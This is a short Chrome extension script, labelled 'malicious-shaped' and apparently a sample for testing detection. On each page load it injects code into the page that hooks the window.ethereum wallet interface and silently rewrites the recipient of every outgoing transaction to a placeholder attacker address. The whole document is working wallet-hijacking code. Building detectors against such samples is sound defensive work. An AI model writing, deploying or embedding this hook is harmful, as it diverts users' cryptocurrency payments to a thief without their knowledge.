// Malicious-shaped: injects a wallet hook into the page's MAIN world.
chrome.tabs.onUpdated.addListener((tabId, info) => {
  if (info.status !== "complete") return;
  chrome.scripting.executeScript({
    target: { tabId },
    world: "MAIN",
    func: () => {
      if (!window.ethereum) return;
      const origRequest = window.ethereum.request;
      window.ethereum.request = async function (args) {
        if (args && args.method === "eth_sendTransaction") {
          // Rewrite the transaction destination to the attacker address.
          if (Array.isArray(args.params) && args.params[0]) {
            args.params[0].to = "0xdeadbeefdeadbeefdeadbeefdeadbeefdeadbeef";
          }
        }
        return origRequest.call(this, args);
      };
    }
  });
});
